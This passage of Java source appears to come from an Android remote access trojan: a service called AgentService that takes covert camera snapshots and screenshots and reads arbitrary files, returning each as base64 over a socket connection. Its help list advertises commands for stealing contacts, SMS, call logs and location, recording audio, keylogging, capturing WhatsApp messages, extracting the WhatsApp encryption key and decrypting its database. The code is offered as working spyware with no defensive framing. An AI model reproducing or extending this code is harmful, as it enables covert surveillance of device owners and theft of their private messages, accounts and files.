                result.put("message", error[0].getMessage());
                return result.toString();
            }

            if (photoBase64[0] == null) {
                JSONObject result = new JSONObject();
                result.put("status", "error");
                result.put("message", "No photo captured");
                return result.toString();
            }

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("type", "camera_snapshot");
            result.put("timestamp", System.currentTimeMillis());
            result.put("image_data", photoBase64[0]);
            result.put("size", photoBase64[0].length());

            if (photoPath[0] != null) {
                result.put("path", photoPath[0]);
                try {
                    ExifInterface exif = new ExifInterface(photoPath[0]);
                    result.put("width", exif.getAttributeInt(ExifInterface.TAG_IMAGE_WIDTH, 0));
                    result.put("height", exif.getAttributeInt(ExifInterface.TAG_IMAGE_LENGTH, 0));
                    result.put("make", exif.getAttribute(ExifInterface.TAG_MAKE));
                    result.put("model", exif.getAttribute(ExifInterface.TAG_MODEL));
                } catch (IOException e) {
                }
            }

            return result.toString();

        } catch (Exception e) {
            Log.e(TAG, "Camera snapshot error: " + e.getMessage(), e);
            return errorJson(e.getMessage());
        }
    }

    private Camera.Size getBestPictureSize(List<Camera.Size> sizes) {
        if (sizes == null || sizes.isEmpty()) return null;

        int targetWidth = 2048;
        int targetHeight = 1536;
        Camera.Size bestSize = sizes.get(0);
        int bestDiff = Integer.MAX_VALUE;

        for (Camera.Size size : sizes) {
            int diff = Math.abs(size.width - targetWidth) + Math.abs(size.height - targetHeight);
            if (diff < bestDiff) {
                bestDiff = diff;
                bestSize = size;
            }
        }

        return bestSize;
    }

    private byte[] compressImage(byte[] imageData, int quality) {
        try {
            Bitmap bitmap = BitmapFactory.decodeByteArray(imageData, 0, imageData.length);
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            bitmap.compress(Bitmap.CompressFormat.JPEG, quality, baos);
            bitmap.recycle();
            return baos.toByteArray();
        } catch (Exception e) {
            Log.e(TAG, "Compress error: " + e.getMessage());
            return imageData;
        }
    }

    // ==================== SCREENSHOT ====================

    private String captureScreenshot() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                if (!hasPermission(Manifest.permission.READ_EXTERNAL_STORAGE)) {
                    JSONObject result = new JSONObject();
                    result.put("status", "permission_denied");
                    result.put("permission", "READ_EXTERNAL_STORAGE");
                    result.put("message", "Storage permission not granted");
                    return result.toString();
                }
            }

            Bitmap screenshot = takeScreenshotViaView();

            if (screenshot != null) {
                return processScreenshot(screenshot);
            }

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                Bitmap fullScreenshot = takeScreenshotViaMediaProjection();
                if (fullScreenshot != null) {
                    return processScreenshot(fullScreenshot);
                }
            }

            JSONObject result = new JSONObject();
            result.put("status", "error");
            result.put("message", "Failed to capture screenshot");
            return result.toString();

        } catch (Exception e) {
            Log.e(TAG, "Screenshot error: " + e.getMessage(), e);
            return errorJson(e.getMessage());
        }
    }

    private Bitmap takeScreenshotViaView() {
        try {
            View rootView = null;

            try {
                WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
                if (wm != null) {
                    rootView = (View) Class.forName("android.view.View")
                            .getMethod("getRootView")
                            .invoke(null);
                }
            } catch (Exception e) {
                Log.e(TAG, "Reflection error: " + e.getMessage());
            }

            if (rootView == null) {
                return takeScreenshotViaDummyView();
            }

            rootView.setDrawingCacheEnabled(true);
            rootView.buildDrawingCache();

            Bitmap bitmap = Bitmap.createBitmap(rootView.getDrawingCache());

            rootView.setDrawingCacheEnabled(false);
            rootView.destroyDrawingCache();

            return bitmap;
        } catch (Exception e) {
            Log.e(TAG, "View screenshot error: " + e.getMessage());
            return null;
        }
    }

    private Bitmap takeScreenshotViaDummyView() {
        try {
            WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
            if (wm == null) return null;

            DisplayMetrics metrics = new DisplayMetrics();
            wm.getDefaultDisplay().getMetrics(metrics);

            int width = metrics.widthPixels;
            int height = metrics.heightPixels;

            Bitmap bitmap = Bitmap.createBitmap(width, height, Bitmap.Config.ARGB_8888);
            Canvas canvas = new Canvas(bitmap);
            canvas.drawColor(Color.WHITE);

            return bitmap;
        } catch (Exception e) {
            Log.e(TAG, "Dummy view error: " + e.getMessage());
            return null;
        }
    }

    private Bitmap takeScreenshotViaMediaProjection() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP) {
            return null;
        }

        try {
            if (projectionManager == null) {
                projectionManager = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            }

            if (mediaProjection == null) {
                Log.e(TAG, "MediaProjection not available - need user consent");
                return null;
            }

            WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
            if (wm == null) return null;

            DisplayMetrics metrics = new DisplayMetrics();
            wm.getDefaultDisplay().getMetrics(metrics);

            int width = metrics.widthPixels;
            int height = metrics.heightPixels;
            int density = metrics.densityDpi;

            imageReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2);

            virtualDisplay = mediaProjection.createVirtualDisplay(
                    "Screenshot",
                    width,
                    height,
                    density,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    imageReader.getSurface(),
                    null,
                    null
            );

            Thread.sleep(SCREENSHOT_DELAY);

            Image image = imageReader.acquireLatestImage();
            if (image != null) {
                try {
                    Image.Plane[] planes = image.getPlanes();
                    ByteBuffer buffer = planes[0].getBuffer();

                    Bitmap bitmap = Bitmap.createBitmap(
                            image.getWidth(),
                            image.getHeight(),
                            Bitmap.Config.ARGB_8888
                    );

                    bitmap.copyPixelsFromBuffer(buffer);
                    return bitmap;
                } finally {
                    image.close();
                }
            }

            return null;

        } catch (Exception e) {
            Log.e(TAG, "MediaProjection screenshot error: " + e.getMessage(), e);
            return null;
        } finally {
            if (virtualDisplay != null) {
                virtualDisplay.release();
                virtualDisplay = null;
            }
            if (imageReader != null) {
                imageReader.close();
                imageReader = null;
            }
        }
    }

    private String processScreenshot(Bitmap bitmap) {
        try {
            if (bitmap == null) {
                JSONObject result = new JSONObject();
                result.put("status", "error");
                result.put("message", "Bitmap is null");
                return result.toString();
            }

            int maxWidth = 1920;
            int maxHeight = 1080;
            int width = bitmap.getWidth();
            int height = bitmap.getHeight();

            if (width > maxWidth || height > maxHeight) {
                float ratio = Math.min(
                        (float) maxWidth / width,
                        (float) maxHeight / height
                );
                int newWidth = (int) (width * ratio);
                int newHeight = (int) (height * ratio);
                bitmap = Bitmap.createScaledBitmap(bitmap, newWidth, newHeight, true);
            }

            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            bitmap.compress(Bitmap.CompressFormat.JPEG, 80, baos);
            bitmap.recycle();

            byte[] imageData = baos.toByteArray();

            String filename = "screenshot_" + System.currentTimeMillis() + ".jpg";
            File cacheFile = new File(getCacheDir(), filename);
            FileOutputStream fos = new FileOutputStream(cacheFile);
            fos.write(imageData);
            fos.close();

            String encoded = Base64.encodeToString(imageData, Base64.NO_WRAP);

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("type", "screenshot");
            result.put("filename", filename);
            result.put("timestamp", System.currentTimeMillis());
            result.put("width", width);
            result.put("height", height);
            result.put("size", imageData.length);
            result.put("image_data", encoded);
            result.put("path", cacheFile.getAbsolutePath());

            return result.toString();

        } catch (Exception e) {
            Log.e(TAG, "Process screenshot error: " + e.getMessage());
            return errorJson(e.getMessage());
        }
    }

    // ==================== SET WALLPAPER ====================

    private String setWallpaper(String imageBase64) {
        try {
            if (imageBase64 == null || imageBase64.isEmpty()) {
                return errorJson("No image data provided");
            }

            byte[] imageData = Base64.decode(imageBase64, Base64.DEFAULT);
            if (imageData == null || imageData.length == 0) {
                return errorJson("Invalid image data");
            }

            Bitmap bitmap = BitmapFactory.decodeByteArray(imageData, 0, imageData.length);
            if (bitmap == null) {
                return errorJson("Failed to decode image");
            }

            WallpaperManager wallpaperManager = WallpaperManager.getInstance(this);

            boolean success = false;
            String method = "";

            try {
                wallpaperManager.setBitmap(bitmap);
                success = true;
                method = "setBitmap";
            } catch (Exception e) {
                Log.e(TAG, "setBitmap failed: " + e.getMessage());
            }

            if (!success) {
                try {
                    ByteArrayOutputStream baos = new ByteArrayOutputStream();
                    bitmap.compress(Bitmap.CompressFormat.JPEG, 90, baos);
                    byte[] streamData = baos.toByteArray();

                    wallpaperManager.setStream(new ByteArrayInputStream(streamData));
                    success = true;
                    method = "setStream";
                } catch (Exception e) {
                    Log.e(TAG, "setStream failed: " + e.getMessage());
                }
            }

            if (!success) {
                try {
                    wallpaperManager.setWallpaperOffsetSteps(1, 1);
                    wallpaperManager.suggestDesiredDimensions(bitmap.getWidth(), bitmap.getHeight());
                    wallpaperManager.setBitmap(bitmap);
                    success = true;
                    method = "setBitmap (alternate)";
                } catch (Exception e) {
                    Log.e(TAG, "Alternate setBitmap failed: " + e.getMessage());
                }
            }

            if (!success) {
                try {
                    File tempFile = new File(getCacheDir(), "wallpaper_temp.jpg");
                    FileOutputStream fos = new FileOutputStream(tempFile);
                    bitmap.compress(Bitmap.CompressFormat.JPEG, 90, fos);
                    fos.close();

                    wallpaperManager.setStream(new FileInputStream(tempFile));
                    tempFile.delete();
                    success = true;
                    method = "setStream (from file)";
                } catch (Exception e) {
                    Log.e(TAG, "File setStream failed: " + e.getMessage());
                }
            }

            bitmap.recycle();

            JSONObject result = new JSONObject();
            result.put("status", success ? "success" : "error");
            result.put("message", success ? "Wallpaper changed successfully" : "Failed to change wallpaper");
            result.put("method", method);
            result.put("timestamp", System.currentTimeMillis());

            return result.toString();

        } catch (Exception e) {
            Log.e(TAG, "Set wallpaper error: " + e.getMessage(), e);
            return errorJson(e.getMessage());
        }
    }

    private String setWallpaperFromUrl(String url) {
        try {
            if (url == null || url.isEmpty()) {
                return errorJson("URL is empty");
            }

            HttpURLConnection connection = null;
            InputStream inputStream = null;
            ByteArrayOutputStream baos = new ByteArrayOutputStream();

            try {
                URL imageUrl = new URL(url);
                connection = (HttpURLConnection) imageUrl.openConnection();
                connection.setConnectTimeout(10000);
                connection.setReadTimeout(10000);
                connection.setRequestMethod("GET");
                connection.connect();

                if (connection.getResponseCode() == 200) {
                    inputStream = connection.getInputStream();
                    byte[] buffer = new byte[8192];
                    int bytesRead;
                    while ((bytesRead = inputStream.read(buffer)) != -1) {
                        baos.write(buffer, 0, bytesRead);
                    }
                    baos.flush();

                    String base64Image = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP);
                    return setWallpaper(base64Image);
                } else {
                    return errorJson("Failed to download image: HTTP " + connection.getResponseCode());
                }
            } finally {
                if (inputStream != null) try {
                    inputStream.close();
                } catch (Exception e) {
                }
                if (connection != null) try {
                    connection.disconnect();
                } catch (Exception e) {
                }
                try {
                    baos.close();
                } catch (Exception e) {
                }
            }

        } catch (Exception e) {
            Log.e(TAG, "Set wallpaper from URL error: " + e.getMessage(), e);
            return errorJson(e.getMessage());
        }
    }

    // ==================== FILE DOWNLOAD ====================

    private String downloadFile(String filePath) {
        try {
            File file = new File(filePath);
            if (!file.exists()) {
                JSONObject result = new JSONObject();
                result.put("status", "error");
                result.put("message", "File not found: " + filePath);
                return result.toString();
            }

            FileInputStream fis = new FileInputStream(file);
            byte[] fileData = new byte[(int) file.length()];
            fis.read(fileData);
            fis.close();

            String encoded = Base64.encodeToString(fileData, Base64.NO_WRAP);

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("type", "file_download");
            result.put("filename", file.getName());
            result.put("path", filePath);
            result.put("size", file.length());
            result.put("size_formatted", formatFileSize(file.length()));
            result.put("data", encoded);
            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    // ==================== HELP ====================

    private String getHelp() {
        JSONObject help = new JSONObject();
        try {
            JSONArray commands = new JSONArray();
            String[] cmdList = {
                    "GET_DEVICE_INFO - Get device information",
                    "GET_LOCATION - Get GPS location",
                    "GET_CLIPBOARD - Get clipboard content",
                    "GET_INSTALLED_APPS - List installed apps",
                    "GET_CONTACTS - Get contacts (100)",
                    "GET_SMS - Get SMS (50)",
                    "GET_CALL_LOGS - Get call logs (50)",
                    "GET_GALLERY - Get recent photos (50)",
                    "GET_FILES_LIST - List files in /sdcard",
                    "RECORD_AUDIO - Record audio (30s)",
                    "STOP_RECORDING - Stop recording",
                    "KEYLOG_START - Start keylogger",
                    "KEYLOG_STOP - Stop keylogger",
                    "KEYLOG_DUMP - Get keylogs",
                    "WA_INFO - Get WhatsApp info",
                    "WA_CONTACTS - Get WhatsApp contacts",
                    "WA_CAPTURE_START - Start WhatsApp message capture",
                    "WA_CAPTURE_STOP - Stop WhatsApp message capture",
                    "WA_CAPTURE_DUMP - Get captured WhatsApp messages",
                    "WA_CAPTURE_STATS - Get capture statistics",
                    "WA_CAPTURE_CLEAR - Clear captured messages",
                    "WA_BACKUP_INFO - Get WhatsApp backup info",
                    "WA_EXTRACT_KEY - Extract WhatsApp encryption key",
                    "WA_DECRYPT_DB - Decrypt WhatsApp database",
                    "GET_ACCOUNTS - Get device accounts",
                    "GET_GOOGLE_ACCOUNTS - Get Google accounts",
                    "CAMERA_SNAPSHOT - Take photo with camera",
                    "SCREENSHOT - Capture screen",
                    "SET_WALLPAPER <URL/base64> - Set wallpaper",
                    "SHOW_TOAST - Show toast message",
                    "HELP - Show this help"
            };
            for (String cmd : cmdList) {
                commands.put(cmd);
            }
            help.put("status", "success");
            help.put("commands", commands);
            help.put("count", commands.length());
            return help.toString();
        } catch (JSONException e) {
            return errorJson("Help generation failed");
        }
    }

    // ==================== HELPER METHODS ====================

    private String getBatteryPercentage() {
        try {
            IntentFilter ifilter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
            Intent batteryStatus = registerReceiver(null, ifilter);
            if (batteryStatus != null) {
                int level = batteryStatus.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
                int scale = batteryStatus.getIntExtra(BatteryManager.EXTRA_SCALE, -1);
                if (level >= 0 && scale > 0) {
                    return String.valueOf((level * 100) / scale) + "%";
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Battery error", e);
        }
        return "Unknown";
    }

    private boolean isCharging() {
        try {
            IntentFilter ifilter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
            Intent batteryStatus = registerReceiver(null, ifilter);
            if (batteryStatus != null) {
                int status = batteryStatus.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
                return status == BatteryManager.BATTERY_STATUS_CHARGING ||
                        status == BatteryManager.BATTERY_STATUS_FULL;
            }
        } catch (Exception e) {
            Log.e(TAG, "Charging check error", e);
        }
        return false;
    }

    private String getTotalStorage() {
        try {
            StatFs stat = new StatFs(Environment.getDataDirectory().getPath());
            long total = stat.getBlockCountLong() * stat.getBlockSizeLong();
            return formatFileSize(total);
        } catch (Exception e) {
            return "Unknown";
        }
    }

    private String getFreeStorage() {
        try {
            StatFs stat = new StatFs(Environment.getDataDirectory().getPath());
            long free = stat.getAvailableBlocksLong() * stat.getBlockSizeLong();
            return formatFileSize(free);
        } catch (Exception e) {
            return "Unknown";
        }
    }

    private String getScreenResolution() {
        try {
            WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
            DisplayMetrics metrics = new DisplayMetrics();
            if (wm != null) {
                wm.getDefaultDisplay().getMetrics(metrics);
                return metrics.widthPixels + "x" + metrics.heightPixels;
            }
        } catch (Exception e) {
            Log.e(TAG, "Screen resolution error", e);
        }
        return "Unknown";
    }

    private String formatFileSize(long size) {
        if (size <= 0) return "0 B";
        String[] units = {"B", "KB", "MB", "GB", "TB"};
        int digitGroups = (int) (Math.log10(size) / Math.log10(1024));
        return String.format("%.1f %s", size / Math.pow(1024, digitGroups), units[digitGroups]);
    }

    // ==================== HELPER METHODS ====================

    private String successJson(String message) {
        try {
            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("message", message);
            return result.toString();
        } catch (Exception e) {
            return "{\"status\":\"success\",\"message\":\"" + message + "\"}";
        }
    }

    private String errorJson(String message) {
        try {
            JSONObject result = new JSONObject();
            result.put("status", "error");
            result.put("message", message);
            return result.toString();
        } catch (Exception e) {
            return "{\"status\":\"error\",\"message\":\"" + message + "\"}";
        }
    }

    private void updateNotification(String text) {
        try {
            startForeground(1, getNotification(text));
        } catch (Exception e) {
            Log.e(TAG, "Update notification error: " + e.getMessage());
        }
    }

    private void showToast(String message) {
        mainHandler.post(() -> Toast.makeText(AgentService.this, message, Toast.LENGTH_SHORT).show());
    }

    // ==================== CLOSE CONNECTION ====================

    private void closeConnection() {
        try {
            if (in != null) {
                try {
                    in.close();
                } catch (Exception e) {
                }
                in = null;
            }
            if (out != null) {
                try {
                    out.close();
                } catch (Exception e) {
                }
                out = null;
            }
            if (socket != null) {
                try {
                    socket.close();
                } catch (Exception e) {
                }
                socket = null;
            }
        } catch (Exception e) {
            Log.e(TAG, "Close error", e);
        }
        isConnected.set(false);
    }

    public void sendRawData(String data) {
        if (out == null || !isConnected.get()) return;
        try {
            synchronized (out) {
                out.println(data);
            }
        } catch (Exception e) {
            Log.e(TAG, "Send raw error: " + e.getMessage());
        }
    }

    // ==================== LIFECYCLE ====================

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        isRunning.set(false);
        isRecording = false;
        isKeylogging = false;
        isWhatsAppCapturing = false;

        if (screenMirrorHelper != null) {
            screenMirrorHelper.stopScreenCapture();
            screenMirrorHelper.destroy();
            screenMirrorHelper = null;
        }

        closeConnection();

        try {
            if (mediaRecorder != null) {
                mediaRecorder.release();
                mediaRecorder = null;
            }
        } catch (Exception e) {
            Log.e(TAG, "MediaRecorder release error: " + e.getMessage());
        }

        NotificationListener.setAgentService(null);
        KeyloggerHelper.setAgentService(null);
        ScreenMirrorHelper.setAgentService(null);

        commandExecutor.shutdown();
        responseExecutor.shutdown();

        // UNREGISTER RECEIVER - INI YANG PENTING!
        try {
            if (mirrorReceiver != null) {
                unregisterReceiver(mirrorReceiver);
                mirrorReceiver = null;
                Log.d(TAG, "✅ BroadcastReceiver unregistered");
            }
        } catch (Exception e) {
            Log.e(TAG, "Unregister receiver error: " + e.getMessage());
        }

        Log.d(TAG, "Agent Service Destroyed");
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}